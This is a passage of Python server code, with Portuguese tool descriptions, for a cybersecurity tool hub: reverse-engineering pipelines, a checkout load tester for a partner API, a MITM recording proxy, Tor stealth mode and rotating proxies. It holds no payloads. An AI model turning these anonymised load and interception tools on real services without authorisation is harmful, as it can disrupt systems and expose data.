        "short": "Esteira unificada de engenharia reversa completa passo a passo (8 etapas).",
        "full": "Executa a esteira sequencial completa de engenharia reversa em 8 etapas: Integridade/Packers, Formato/CPU, Stack/Runtime, Mitigações/Permissões, APIs Críticas, Strings/IOCs, Desmonte Assembly e Handover ao Gemini.",
        "params": {
            "file_path": "Caminho completo para o arquivo binário ou pacote alvo (.apk, .xapk, .exe, .dll, .elf, .so, .asar).",
            "extract_strings": "Extrair e categorizar strings legíveis e IOCs (padrão: True).",
            "disassemble_entry": "Desmontar instruções no ponto de entrada (padrão: True).",
            "dispatch_to_gemini": "Despachar automaticamente o prompt para o VS Code Gemini (padrão: True).",
        },
    },
    "inspect_apk_xapk": {
        "short": "Inspeciona pacote Android APK ou XAPK (permissões, DEX, frameworks).",
        "full": "Analisa arquivos AndroidManifest.xml (permissões perigosas, flags de segurança como debuggable/cleartext), contagem de classes DEX e bibliotecas nativas .so.",
        "params": {
            "file_path": "Caminho completo para o arquivo .apk ou .xapk.",
        },
    },
    "dispatch_rea_to_gemini": {
        "short": "Gera e despacha prompt de engenharia reversa para a sessão ativa do VS Code Gemini.",
        "full": "Monta um dossiê técnico formatado e o envia diretamente para a fila de mensagens do Antigravity/Gemini.",
        "params": {
            "file_path": "Caminho do arquivo binário analisado.",
            "title": "Título opcional da notificação da amostra.",
        },
    },
    "open_binary": {
        "short": "Carrega e inicializa um executável binário (PE/ELF) para engenharia reversa.",
        "full": "Abre e prepara um arquivo executável para análise estática e triage com o toolkit REA, detectando arquitetura, formato e seções.",
        "params": {
            "file_path": "Caminho do arquivo binário (PE, ELF ou Mach-O) para análise.",
        },
    },
    "binary_overview": {
        "short": "Visão geral do binário: arquitetura, seções, hashes e proteções (DEP/ASLR).",
        "full": "Examina cabeçalhos PE/ELF do binário em sessão, calculando hashes (MD5, SHA256), entropia de seções e identificando mitigações de segurança ativas (DEP/NX, ASLR, SafeSEH, CFG).",
        "params": {
            "file_path": "Caminho opcional do arquivo binário (se omitido, usa a sessão ativa).",
        },
    },
    "search_strings": {
        "short": "Extrai e filtra strings legíveis (ASCII/Unicode) do binário em análise.",
        "full": "Varre o binário em busca de strings de texto legíveis (ASCII e UTF-16), permitindo filtragem por tamanho mínimo, expressões regulares e termos de busca (ex: URLs, caminhos de arquivo, APIs).",
        "params": {
            "query": "Termo de busca textual para filtrar as strings encontradas.",
            "category": "Categoria de strings ('all', 'urls', 'paths', 'registry', 'crypto').",
            "min_length": "Comprimento mínimo de caracteres da string (padrão: 5).",
            "max_results": "Limite máximo de resultados retornados (padrão: 100).",
            "file_path": "Caminho opcional do binário (se omitido, usa a sessão ativa).",
        },
    },
    "list_procedures": {
        "short": "Lista funções, procedimentos e símbolos exportados/importados no binário.",
        "full": "Enumera as funções detectadas, endereços de entrada, símbolos exportados e tabelas de importação (IAT) do arquivo binário carregado.",
        "params": {
            "filter_name": "Filtro textual opcional para o nome da função ou procedimento.",
            "limit": "Limite máximo de procedimentos a retornar (padrão: 100).",
        },
    },
    "read_function_instructions": {
        "short": "Desmonta instruções em assembly x86/x64/ARM a partir de um endereço ou função.",
        "full": "Realiza desmontagem rápida via motor Capstone Disassembler, retornando os mnemônicos e operandos assembly a partir do endereço de memória ou nome da função especificado.",
        "params": {
            "procedure_or_address": "Nome do procedimento ou endereço hexadecimal (ex: 'main', '0x140001000').",
            "offset": "Deslocamento inicial de instruções a partir do início da função (padrão: 0).",
            "limit": "Quantidade de instruções assembly a desmontar (padrão: 50).",
        },
    },
    "get_call_graph": {
        "short": "Gera grafo de chamadas (caller/callee) para uma função do executável.",
        "full": "Analisa o fluxo de controle do binário e constrói o grafo de referências com as funções chamadas (callees) e funções que a chamam (callers).",
        "params": {
            "procedure_or_address": "Nome do procedimento ou endereço de memória alvo.",
            "depth": "Profundidade máxima de exploração da árvore de chamadas (padrão: 1).",
        },
    },
    "procedure_pseudo_code": {
        "short": "Gera pseudocódigo em estilo C descompilado para uma função.",
        "full": "Reconstrói a lógica de controle da função e gera pseudocódigo de alto nível em linguagem C a partir do fluxo de instruções assembly desmontado.",
        "params": {
            "procedure_or_address": "Nome ou endereço da função para gerar o pseudocódigo.",
        },
    },
    "find_xrefs_to_name": {
        "short": "Localiza referências cruzadas (XREFs) para um nome, API ou string.",
        "full": "Identifica todas as instruções e locais de código no binário que fazem referência direta ou indireta a uma função, API importada ou string específica.",
        "params": {
            "target_name": "Nome da função, API ou string para pesquisar referências cruzadas.",
            "max_results": "Limite máximo de referências cruzadas a retornar (padrão: 50).",
        },
    },
    "detect_framework": {
        "short": "Detecta frameworks e tecnologias usadas na aplicação (Electron, .NET, etc.).",
        "full": "Analisa a estrutura de pastas e assinaturas de binários para identificar se o aplicativo foi construído com Electron, .NET Core/Framework, Go, Rust, Flutter, PyInstaller ou C++ nativo.",
        "params": {
            "target_path": "Caminho do arquivo ou diretório a ser inspecionado.",
        },
    },
    "inspect_electron_asar": {
        "short": "Inspeciona e extrai arquivos compactados em pacotes Electron ASAR.",
        "full": "Lê a tabela de cabeçalho do arquivo .asar de aplicações desktop Electron, listando os arquivos JavaScript/HTML internos e permitindo extração rápida para auditoria de código.",
        "params": {
            "asar_path": "Caminho do arquivo .asar do aplicativo Electron.",
            "output_dir": "Diretório de destino opcional para extrair o conteúdo do pacote.",
            "filter_pattern": "Padrão opcional de filtro de arquivos a inspecionar/extrair.",
        },
    },
    "inspect_dotnet": {
        "short": "Inspeciona assemblies .NET compilados, metadados e dependências.",
        "full": "Analisa executáveis e DLLs .NET (CLR), identificando versão do runtime, namespaces, classes principais, métodos e ferramentas de desobfuscação recomendadas.",
        "params": {
            "file_path": "Caminho opcional do executável (.exe) ou biblioteca (.dll) .NET.",
        },
    },
    "rea_doctor": {
        "short": "Verifica integridade do ambiente REA, ferramentas instaladas e dependências.",
        "full": "Executa diagnóstico do ecossistema de engenharia reversa local: testa disponibilidade do Capstone, pefile, pyelftools, Ghidra bridge e dependências de sistema.",
        "params": {},
    },
    "run_checkout_stress_test": {
        "short": "Executa automaticamente o Teste de Carga do Checkout (get_sku -> create_order -> get_order -> get_vouchers_info).",
        "full": "Executa automaticamente o fluxo completo de checkout servidor a servidor na API de parceiros (core/EasyLive): 1) GET /<currency_prefix>/products/sku/:id (2 ou 3 vezes; a última define o SKU comprado) -> 2) POST /<currency_prefix>/orders (com partner_order_id numérico único de 18 dígitos) -> 3) GET /<currency_prefix>/orders/:id -> 4) GET /<currency_prefix>/orders/:id/vouchers_info. Suporta cenários avançados de Black Friday (Funil Navegação vs Compra, Venda Relâmpago Hotspot em 1 SKU e Concorrência Multi-Moedas simultâneas). Dispara os pedidos concorrentemente (VUs calculados pela Lei de Little), coleta latências reais (p95/p99), classifica respostas (2xx, 422 por motivo, rejeitados, 429, 5xx, status 0) e exibe o log detalhado de cada pedido criado.",
        "params": {
            "base_url": "Host alvo sem o prefixo da moeda (ex: 'https://stg.easylive.com.br').",
            "currency_prefix": "Prefixo aberto da moeda ou lista separada por vírgula (ex: 'teste_api, santander_esfera, itau_shop').",
            "sku_ids": "IDs de ticket separados por vírgula (ex: '47602,47728,47738').",
            "api_login": "Login Basic Auth da moeda na API de parceiros. No modo multi-parceiros, aceita lista separada por vírgula ('login1, login2') ou mapeamento ('moeda1:login1, moeda2:login2') ou lido de <MOEDA>_API_LOGIN no ambiente.",
            "api_password": "Senha Basic Auth da moeda na API de parceiros. No modo multi-parceiros, aceita lista separada por vírgula ('pass1, pass2') ou mapeamento ('moeda1:pass1, moeda2:pass2') ou lida de <MOEDA>_API_PASSWORD no ambiente.",
            "profile": "Perfil de carga: 'smoke' (3m, 5/min), 'pilot' (37m, até 80/min), 'full' (1h57m, pico 400/min) ou 'black_friday' (40m, pico 600/min [~3.300 req/min]).",
            "scenario_mode": "Cenário de teste: 'production_read_only' (PRODUÇÃO SEGURA: produtos + consulta de pedidos, 0 criações), 'catalog_browsing_only' (PRODUÇÃO SEGURA: 100% navegação de catálogo, 0 criações), 'standard_checkout' (100% compram), 'black_friday_funnel' (navegação vs compra), 'flash_sale_hotspot' (venda relâmpago no mesmo SKU) ou 'multi_currency' (multi-parceiros simultâneos).",
            "conversion_rate_pct": "Taxa de conversão de compras no funil (padrão: 10.0%).",
            "hotspot_sku_id": "SKU específico para disputa de estoque e contenção de locks na Venda Relâmpago (vazio usa o 1º SKU).",
            "checkouts_count": "Taxa de sessões/checkouts por minuto (ex: 300 sessões/min). O teste roda continuamente de forma persistente distribuindo essa taxa a cada minuto durante o tempo do cenário selecionado.",
            "duration_minutes": "Duração do teste em minutos (0 = padrão nominal do perfil: black_friday=40m, pilot=37m, smoke=3m, full=117m). O teste roda continuamente até atingir este tempo ou ser interrompido pelo botão STOP.",
            "sku_qty": "Quantidade de itens por pedido (padrão: 1).",
            "email_domain": "Domínio dos e-mails de teste (nunca use domínio inexistente para evitar hard bounces na SendGrid).",
            "email_pool_size": "0 cria um e-mail/usuário novo por pedido; N reaproveita N endereços.",
            "cpf_pool": "CPFs separados por vírgula (vazio usa gerador com dígitos verificadores válidos).",
            "order_id_prefix": "1 a 4 dígitos numéricos à frente do RUN_ID (padrão: '77').",
            "run_id": "Identificador da rodada no formato UTC yymmddHHMM (gerado automaticamente se vazio).",
            "request_timeout": "Timeout por requisição HTTP (padrão: '15s').",
            "pre_vus": "Sobrescreve VUs concorrentes calculados pela Lei de Little (0 = calculado).",
            "max_vus": "Sobrescreve maxVUs calculado pela Lei de Little (0 = calculado).",
            "allow_picpay_prefix": "Trava contra pedidos e estornos reais na picpay (padrão: False).",
            "execution_mode": "'live_execute' (padrão: executa automaticamente todos os pedidos via HTTP) ou 'simulate_only' (apenas simulação teórica).",
        },
    },
    "generate_k6_checkout_kit": {
        "short": "Gera os artefatos completos do kit k6: checkout.js, k8s/job.yaml e kustomization.yaml.",
        "full": "Gera o código-fonte completo do kit k6 v2.3.0 (checkout.js com ramping-arrival-rate, setup preflight e classificação de 422 reasons), o manifesto k8s/job.yaml (ExternalSecret placeholder e Job imutável com HOLD_SECONDS sem ttlSecondsAfterFinished nem Replace=true) e o kustomization.yaml para o fluxo GitOps no ArgoCD.",
        "params": {
            "output_dir": "Diretório opcional para gravar os arquivos em disco (vazio apenas exibe no console).",
            "default_profile": "Perfil padrão no manifesto Job ('smoke', 'pilot' ou 'full').",
            "default_base_url": "Host padrão no manifesto ('https://stg.easylive.com.br').",
            "default_currency_prefix": "Prefixo aberto da moeda padrão no manifesto (ex: 'teste_api', 'itau_shop', etc.).",
            "hold_seconds": "Segundos de espera do pod após o fim do teste para copiar /results (padrão: 1800).",
        },
    },
    "preflight_checkout_readiness": {
        "short": "Audita o checklist de pré-requisitos bloqueantes (Ticket, SendGrid, Kong, Cloudflare, MySQL e Limpeza).",
        "full": "Verifica todos os itens bloqueantes antes da largada em stg ou prd: estoque do ticket (not_controlled vs quantity 1,2x), ausência de preço em itau_shop/shopping_livelo, proteção contra hard bounces SendGrid, webhook desligado, allowlist de IP da moeda, exceção no rate-limit de 1000 req/min/IP do Kong, allowlist Cloudflare/Wazuh, janela de manutenção/backup do MySQL sem HA (SAT 05:00 UTC) e script de limpeza.",
        "params": {
            "environment": "Ambiente da rodada ('stg' ou 'prd').",
            "profile": "Perfil de carga ('smoke', 'pilot' ou 'full').",
            "currency_prefix": "Prefixo aberto da moeda (ex: 'teste_api', 'itau_shop', 'shopping_livelo', etc.).",
            "stock_control_type": "Controle de estoque do ticket ('not_controlled' ou 'quantity').",
            "available_stock": "Estoque disponível no catálogo (padrão: 9999).",
            "sku_qty": "Quantidade por pedido (padrão: 1).",
            "has_other_partner_prices": "Marque se o ticket tiver preço ativo na itau_shop ou shopping_livelo.",
            "email_domain_discard_configured": "Marque se o bypass de e-mail ou domínio MX de descarte estiver configurado.",
            "webhook_disabled_on_currency": "Marque se o webhook order.status estiver desligado na teste_api.",
            "ip_whitelisted_on_currency": "Marque se o IP de saída estiver na allowlist da moeda (ip_whitelisting_for_api).",
            "kong_rate_limit_exception_applied": "Marque se houver exceção no rate-limit de 1000 req/min/IP do Kong (obrigatório para 5x/spike).",
            "cloudflare_and_wazuh_allowlisted": "Marque se o IP estiver em allowlist na Cloudflare (managed/BIC) e Wazuh-Block-IP.",
            "mysql_maintenance_and_backup_clear": "Marque se fora da janela SAT 05:00 UTC (02:00 BRT) e após backup das 04:00 UTC.",
            "cleanup_script_ready": "Marque se o script de limpeza revisado pelo time de app/DBA estiver pronto.",
        },
    },
    "list_skills": {
        "short": "Lista o catálogo completo de habilidades ativas e ferramentas do servidor MCP.",
        "full": "Exibe o catálogo completo das habilidades ativas de cibersegurança e suas respectivas ferramentas integradas neste servidor MCP.",
        "params": {},
    },
    "artex_status": {
        "short": "Status ao vivo do ARTEX-CC (PostgreSQL 16, Web UI :9400, Proxy :8788 e grafo).",
        "full": "Consulta o estado completo da instalação local do ARTEX-CC, incluindo PostgreSQL portátil, servidor Web UI, Proxy MITM gravador, certificado CA e resumo do grafo de exploração.",
        "params": {},
    },
    "artex_control": {
        "short": "Inicia ou interrompe o serviço ARTEX-CC + Proxy gravador + PostgreSQL.",
        "full": "Controla o daemon local do ARTEX-CC (PostgreSQL 16.16 em 127.0.0.1:5433, Web UI/MCP em 127.0.0.1:9400 e Proxy MITM em 127.0.0.1:8788).",
        "params": {
            "action": "'start' para iniciar os serviços ou 'stop' para parar o servidor Web/Proxy.",
        },
    },
    "artex_call_tool": {
        "short": "Executa qualquer uma das 69 ferramentas MCP do ARTEX-CC diretamente.",
        "full": "Ponte direta para chamar qualquer ferramenta nativa do servidor MCP ARTEX-CC (graph_overview, insert_assets, report_finding, traffic_search, generate_report, etc.).",
        "params": {
            "tool_name": "Nome exato da ferramenta ARTEX-CC.",
            "arguments": "Objeto JSON com os parâmetros da ferramenta.",
        },
    },
}


async def index_endpoint(request: Request):
    """Serve the single page application HTML."""
    index_file = STATIC_DIR / "index.html"
    if index_file.exists():
        return FileResponse(index_file)
    return PlainTextResponse("Static index.html not found.", status_code=404)


async def info_endpoint(request: Request):
    """Return platform metadata and server health."""
    tools = await server.list_tools()
    timeline = _get_timeline(limit=1)
    stealth_cfg = load_stealth_config()
    return JSONResponse({
        "platform": "Unified Cybersecurity MCP Hub",
        "version": "3.1.0",
        "status": "online",
        "total_tools": len(tools),
        "total_skills": len(SKILL_CATALOG) - 1,  # minus general
        "memory_status": "active",
        "database_file": str(unified_memory.db_path),
        "last_activity": timeline[0]["timestamp"] if timeline else None,
        "stealth_mode": stealth_cfg.get("enabled", False),
        "stealth_config": stealth_cfg,
    })


async def skills_endpoint(request: Request):
    """Return list of active cybersecurity skills with metadata."""
    tools = await server.list_tools()
    # Count tools per skill
    counts: dict[str, int] = {}
    for t in tools:
        skill = TOOL_SKILL_MAP.get(t.name, "general")
        counts[skill] = counts.get(skill, 0) + 1

    skills_list = []
    for skill_id, skill_meta in SKILL_CATALOG.items():
        skills_list.append({
            **skill_meta,
            "tool_count": counts.get(skill_id, 0),
        })

    return JSONResponse({
        "skills": skills_list,
        "total_tools": len(tools),
    })


async def tools_endpoint(request: Request):
    """Return full catalog of tools with their JSON Schema parameters."""
    tools = await server.list_tools()
    tool_list = []

    for t in tools:
        skill_id = TOOL_SKILL_MAP.get(t.name, "general")
        skill_info = SKILL_CATALOG.get(skill_id, SKILL_CATALOG["general"])
        desc_info = TOOL_DESCRIPTIONS_PT.get(t.name, {})

        full_desc = desc_info.get("full", t.description or "Sem descrição fornecida.")
        short_desc = desc_info.get("short", full_desc)
        param_descs = desc_info.get("params", {})

        tool_list.append({
            "name": t.name,
            "description": full_desc,
            "short_description": short_desc,
            "param_descriptions": param_descs,
            "input_schema": t.input_schema,
            "skill": skill_id,
            "skill_name": skill_info["name"],
            "skill_icon": skill_info["icon"],
            "skill_color": skill_info["color"],
            "example_payload": TOOL_EXAMPLES.get(t.name, {}),
            "scenario_presets": TOOL_SCENARIO_PRESETS.get(t.name, []),
        })

    # Sort tools: stress_test first, then alphabetical by skill
    tool_list.sort(key=lambda x: (0 if x["skill"] == "stress_test" else 1, x["skill"], x["name"]))

    return JSONResponse({
        "total": len(tool_list),
        "tools": tool_list,
    })


async def execute_tool_endpoint(request: Request):
    """Execute any registered MCP tool and return the output with execution metrics."""
    tool_name = request.path_params.get("tool_name", "")

    try:
        body = await request.json()
    except Exception:
        body = {}

    arguments = body.get("arguments", {})
    if not isinstance(arguments, dict):
        arguments = {}

    start_time = time.perf_counter()
    try:
        call_res = await server.call_tool(tool_name, arguments)
        duration_ms = round((time.perf_counter() - start_time) * 1000, 2)

        raw_text = ""
        parsed_data = None

        if call_res.content:
            raw_text = call_res.content[0].text
            try:
                parsed_data = json.loads(raw_text)
            except Exception:
                parsed_data = raw_text

        is_err = getattr(call_res, "is_error", False)
        if isinstance(parsed_data, dict) and "error" in parsed_data:
            is_err = True

        return JSONResponse({
            "tool": tool_name,
            "success": not is_err,
            "is_error": is_err,
            "duration_ms": duration_ms,
            "data": parsed_data,
            "raw_text": raw_text,
        })
    except Exception as e:
        import traceback
        traceback.print_exc()
        duration_ms = round((time.perf_counter() - start_time) * 1000, 2)
        return JSONResponse({
            "tool": tool_name,
            "success": False,
            "is_error": True,
            "error": str(e),
            "duration_ms": duration_ms,
            "data": {"error": str(e)},
        }, status_code=500)


async def memory_timeline_endpoint(request: Request):
    """Retrieve chronological audit timeline from persistent memory."""
    skill = request.query_params.get("skill") or None
    limit = int(request.query_params.get("limit", "50"))
    timeline = _get_timeline(skill=skill, limit=limit)
    return JSONResponse({"timeline": timeline})


async def memory_recall_endpoint(request: Request):
    """Search and recall findings from persistent memory."""
    query = request.query_params.get("query") or None
    skill = request.query_params.get("skill") or None
    category = request.query_params.get("category") or None
    tag = request.query_params.get("tag") or None
    limit = int(request.query_params.get("limit", "20"))
    findings = _recall(query=query, skill=skill, tag=tag, category=category, limit=limit)
    return JSONResponse({"findings": findings})


async def memory_remember_endpoint(request: Request):
    """Store finding into persistent memory."""
    try:
        body = await request.json()
    except Exception:
        return JSONResponse({"error": "Invalid JSON body"}, status_code=400)

    title = body.get("title", "")
    content = body.get("content", "")
    category = body.get("category", "finding")
    tags = body.get("tags")
    skill = body.get("skill", "general")
    target_ref = body.get("target_ref")

    res = _remember(
        title=title,
        content=content,
        category=category,
        tags=tags,
        skill=skill,
        target_ref=target_ref,
    )
    return JSONResponse(res)


async def memory_report_endpoint(request: Request):
    """Export formatted Markdown dossier."""
    skill = request.query_params.get("skill") or None
    report_md = _export_investigation_report(skill=skill)
    return PlainTextResponse(report_md, media_type="text/markdown")


async def memory_clear_endpoint(request: Request):
    """Clear memory."""
    res = _clear_memory(confirm=True)
    return JSONResponse(res)


async def stealth_status_endpoint(request: Request):
    """Return current stealth mode configuration and active status."""
    cfg = load_stealth_config()
    return JSONResponse(cfg)


async def stealth_configure_endpoint(request: Request):
    """Configure and toggle stealth mode."""
    try:
        body = await request.json()
    except Exception:
        body = {}
    enabled = body.get("enabled", True)
    proxy_url = body.get("proxy_url", "socks5://127.0.0.1:9050")
    dns_over_tor = body.get("dns_over_tor", True)
    res = _configure_stealth_mode(enabled=enabled, proxy_url=proxy_url, dns_over_tor=dns_over_tor)
    return JSONResponse(res)


async def stealth_test_endpoint(request: Request):
    """Test connectivity to the Tor Onion node."""
    try:
        body = await request.json()
    except Exception:
        body = {}
    proxy_url = body.get("proxy_url")
    timeout = float(body.get("timeout", 6.0))
    res = _test_tor_connection(proxy_url=proxy_url, timeout=timeout)
    return JSONResponse(res)


async def proxy_pool_status_endpoint(request: Request):
    """Return current rotating proxy pool configuration, status and detected exit IPs."""
    cfg = _load_proxy_pool_config()
    return JSONResponse(cfg)


async def proxy_pool_configure_endpoint(request: Request):
    """Configure and toggle the rotating proxy pool."""
    try:
        body = await request.json()
    except Exception:
        body = {}
    enabled = body.get("enabled", False)
    proxies = body.get("proxies", [])
    rotation_mode = body.get("rotation_mode", "round_robin")
    gateway_url = body.get("gateway_url", "")
    res = _configure_proxy_pool(
        enabled=enabled,
        proxies=proxies,
        rotation_mode=rotation_mode,
        gateway_url=gateway_url,
    )
    return JSONResponse(res)


async def proxy_pool_test_endpoint(request: Request):
    """Test connectivity of proxies in the pool and discover their public exit IPs."""
    try:
        body = await request.json()
    except Exception:
        body = {}
    proxy_list = body.get("proxies")
    rotation_mode = body.get("rotation_mode", "")
    gateway_url = body.get("gateway_url", "")
    timeout = float(body.get("timeout", 5.0))
    loop = asyncio.get_event_loop()
    res = await loop.run_in_executor(
        None,
        lambda: _test_proxy_pool(
            proxy_list=proxy_list,
            rotation_mode=rotation_mode,
            gateway_url=gateway_url,
            timeout=timeout,
        ),
    )
    return JSONResponse(res)


async def abort_tool_endpoint(request: Request):
    """Emergency abort endpoint to immediately halt running load tests."""
    res = abort_active_stress_test()
    return JSONResponse(res)


async def stress_status_endpoint(request: Request):
    """Retrieve live status, real-time execution telemetry and progress of running stress test."""
    return JSONResponse(get_active_stress_status())


async def stress_report_endpoint(request: Request):
    """Retrieve the consolidated report of the last completed or stopped stress test."""
    rep = get_last_stress_report()
    return JSONResponse(rep)


async def stress_append_docx_endpoint(request: Request):
    """Append the last completed stress test as a new battery in the DOCX report."""
    rep = get_last_stress_report()
    if not rep or not rep.get("summary"):
        return JSONResponse({"success": False, "error": "Nenhum teste recente encontrado na memória para anexar."})

    from mcp_sec_analyzer.skills.stress_test.report_docx import append_battery_to_report
    report_path = os.path.abspath("reports/Relatorio_Teste_Carga_Black_Friday_EasyLive.docx")

    lsum = rep.get("summary", {})
    target = rep.get("target", {})
    battery_data = {
        "run_id": rep.get("run_id", "Manual"),
        "profile": rep.get("profile", "black_friday"),
        "scenario_mode": rep.get("scenario_mode", target.get("scenario_mode", "standard")),
        "sessions_completed": lsum.get("checkouts_executed", 0),
        "orders_created": lsum.get("orders_created_2xx", 0),
        "get_sku_success": lsum.get("get_sku_200", 0),
        "get_sku_total": lsum.get("get_sku_total", 0),
        "latest_sku_latency_ms": rep.get("step_metrics", {}).get("get_sku", {}).get("p95_ms", 0.0),
        "latest_order_latency_ms": rep.get("step_metrics", {}).get("create_order", {}).get("p95_ms", 0.0) or rep.get("step_metrics", {}).get("get_order", {}).get("p95_ms", 0.0),
        "errors_5xx": lsum.get("http_5xx_errors", 0),
        "errors_422": lsum.get("business_failed_422", 0),
        "errors_429": lsum.get("http_429_rate_limited", 0),
        "target_url": target.get("base_url", ""),
        "currency": target.get("currency_prefix", ""),
    }

    out_file = append_battery_to_report(report_path, battery_num=2, battery_data=battery_data)
    return JSONResponse({
        "success": True,
        "message": f"Bateria anexada com sucesso ao relatório DOCX: {os.path.basename(out_file)}",
        "file_path": out_file
    })


async def download_docx_endpoint(request: Request):
    """Download the consolidated Word DOCX report."""
    report_path = os.path.abspath("reports/Relatorio_Teste_Carga_Black_Friday_EasyLive.docx")
    if not os.path.exists(report_path):
        return PlainTextResponse("Relatório DOCX ainda não gerado.", status_code=404)
    return FileResponse(
        report_path,
        media_type="application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        filename="Relatorio_Teste_Carga_Black_Friday_EasyLive.docx"
    )


async def download_stress_kit_endpoint(request: Request):
    """Download the self-contained stress test kit for analysts (.zip)."""
    zip_path = os.path.abspath("exported_stress_test/stress_test_analistas.zip")
    if not os.path.exists(zip_path):
        return PlainTextResponse("Kit de teste de estresse ainda não gerado.", status_code=404)
    return FileResponse(
        zip_path,
        media_type="application/zip",
        filename="stress_test_analistas.zip"
    )


async def rea_upload_endpoint(request: Request):
    """Receive uploaded binary (.apk, .xapk, .exe, .elf, etc.) or multiple split APK files, execute the unified 8-stage REA Conveyor Pipeline, and dispatch prompt to VS Code Gemini."""
    try:
        form = await request.form()
        uploaded_items = []
        for key, value in form.multi_items():
            if hasattr(value, "filename") and value.filename:
                uploaded_items.append(value)

        if not uploaded_items:
            return JSONResponse({"error": "Nenhum arquivo enviado. Envie um ou mais arquivos multipart/form-data."}, status_code=400)

        # Single file upload
        if len(uploaded_items) == 1:
            upload_file = uploaded_items[0]
            raw_filename = os.path.basename(upload_file.filename)
            safe_name = re.sub(r'[^a-zA-Z0-9_.-]', '_', raw_filename) or f"binary_{int(time.time())}.bin"
            dest_path = UPLOAD_DIR / safe_name
            with dest_path.open("wb") as out_f:
                while True:
                    chunk = await upload_file.read(2 * 1024 * 1024)
                    if not chunk:
                        break
                    out_f.write(chunk)
            target_path = dest_path

        # Multiple split files (e.g. XAPK folder contents: base.apk, config.*.apk, manifest.json)
        else:
            bundle_label = None
            for item in uploaded_items:
                bn = os.path.basename(item.filename)
                if bn.lower().endswith(".apk") and not bn.lower().startswith("config.") and bn.lower() != "base.apk":
                    bundle_label = re.sub(r'[^a-zA-Z0-9_.-]', '_', bn[:-4]) + "_xapk"
                    break
            if not bundle_label:
                bundle_label = f"xapk_bundle_{int(time.time())}"

            bundle_dir = UPLOAD_DIR / bundle_label
            bundle_dir.mkdir(parents=True, exist_ok=True)
            for upload_file in uploaded_items:
                raw_filename = os.path.basename(upload_file.filename)
                safe_name = re.sub(r'[^a-zA-Z0-9_.-]', '_', raw_filename) or f"file_{int(time.time())}.bin"
                target_file = bundle_dir / safe_name
                with target_file.open("wb") as out_f:
                    while True:
                        chunk = await upload_file.read(2 * 1024 * 1024)
                        if not chunk:
                            break
                        out_f.write(chunk)
            target_path = bundle_dir

        # Execute Unified 8-Stage REA Conveyor Pipeline on file or split bundle directory!
        pipeline_res = _execute_rea_conveyor_pipeline(
            file_path=str(target_path),
            extract_strings_flag=True,
            disassemble_entry_flag=True,
            dispatch_to_gemini_flag=True,
        )
        return JSONResponse(pipeline_res)
    except Exception as e:
        return JSONResponse({"error": f"Falha no processamento do upload: {str(e)}"}, status_code=500)


async def rea_pipeline_endpoint(request: Request):
    """Execute the unified 8-stage REA Conveyor Pipeline on an existing local binary path."""
    try:
        body = await request.json()
        target_path = body.get("file_path", "")
        if not target_path:
            return JSONResponse({"error": "Parâmetro 'file_path' é obrigatório."}, status_code=400)

        extract_strings = body.get("extract_strings", True)
        disassemble_entry = body.get("disassemble_entry", True)
        dispatch_to_gemini = body.get("dispatch_to_gemini", True)

        pipeline_res = _execute_rea_conveyor_pipeline(
            file_path=target_path,
            extract_strings_flag=extract_strings,
            disassemble_entry_flag=disassemble_entry,
            dispatch_to_gemini_flag=dispatch_to_gemini,
        )
        return JSONResponse(pipeline_res)
    except Exception as e:
        return JSONResponse({"error": f"Falha na esteira REA: {str(e)}"}, status_code=500)


async def rea_dispatch_endpoint(request: Request):
    """Manually re-dispatch a prompt to the open VS Code Gemini session."""
    try:
        body = await request.json()
        prompt = body.get("prompt", "")
        title = body.get("title", "Amostra REA")
        conv_id = body.get("conversation_id")
        if not prompt:
            return JSONResponse({"error": "Prompt não pode ser vazio"}, status_code=400)

        dispatch_res = _dispatch_to_gemini_session(
            prompt_text=prompt,
            conversation_id=conv_id,
            title=title,
        )
        return JSONResponse(dispatch_res)
    except Exception as e:
        return JSONResponse({"error": str(e)}, status_code=500)


async def rea_history_endpoint(request: Request):
    """List recent binary uploads and triage sessions (both files and split APK bundles)."""
    try:
        items = []
        if UPLOAD_DIR.exists():
            for f in sorted(UPLOAD_DIR.iterdir(), key=lambda p: p.stat().st_mtime, reverse=True)[:30]:
                if f.is_file():
                    items.append({
                        "name": f.name,
                        "path": str(f),
                        "is_bundle": False,
                        "size": f.stat().st_size,
                        "size_human": f"{f.stat().st_size / (1024*1024):.2f} MB" if f.stat().st_size >= 1048576 else f"{f.stat().st_size / 1024:.2f} KB",
                        "modified": datetime.datetime.fromtimestamp(f.stat().st_mtime, tz=datetime.timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC"),
                    })
                elif f.is_dir():
                    apk_count = len(list(f.glob("*.apk")))
                    total_sz = sum(sf.stat().st_size for sf in f.iterdir() if sf.is_file())
                    items.append({
                        "name": f"📦 {f.name} ({apk_count} splits)",
                        "path": str(f),
                        "is_bundle": True,
                        "split_count": apk_count,
                        "size": total_sz,
                        "size_human": f"{total_sz / (1024*1024):.2f} MB" if total_sz >= 1048576 else f"{total_sz / 1024:.2f} KB",
                        "modified": datetime.datetime.fromtimestamp(f.stat().st_mtime, tz=datetime.timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC"),
                    })
        return JSONResponse({"total": len(items), "uploads": items})
    except Exception as e:
        return JSONResponse({"error": str(e)}, status_code=500)


async def rea_export_copy_endpoint(request: Request):
    """Create a folder inside ~/Documentos/<App_Name>/ with the ready-to-use copy (and merged APK for XAPK) plus all reconstructed source code and architecture documentation."""
    try:
        body = await request.json()
        target_path = body.get("file_path", "")
        if not target_path:
            return JSONResponse({"error": "Parâmetro 'file_path' é obrigatório."}, status_code=400)
        open_folder = body.get("open_folder", True)
        export_res = _export_reconstructed_workspace(
            file_path=target_path,
            open_folder=open_folder,
        )
        if export_res.get("error"):
            return JSONResponse(export_res, status_code=400)
        return JSONResponse(export_res)
    except Exception as e:
        return JSONResponse({"error": f"Falha ao criar cópia e projeto em Documentos: {str(e)}"}, status_code=500)


async def artex_status_endpoint(request: Request):
    """Return full operational status of local ARTEX-CC installation, PG16, Proxy, and active graph."""
    return JSONResponse(_get_artex_status())


async def artex_start_endpoint(request: Request):
    """Start portable PostgreSQL + ARTEX-CC Web UI & Recording Proxy."""
    res = _ensure_artex_web()
    status_code = 200 if res.get("running") else 500
    return JSONResponse({**res, "status": _get_artex_status()}, status_code=status_code)


async def artex_stop_endpoint(request: Request):
    """Stop the ARTEX-CC Web UI & Proxy process."""
    res = _stop_artex_web()
    return JSONResponse({**res, "status": _get_artex_status()})


async def artex_tools_endpoint(request: Request):
    """Return the catalog of 69 ARTEX-CC MCP tools grouped by category."""
    tools = _get_artex_tools()
    categories: dict[str, int] = {}
    for t in tools:
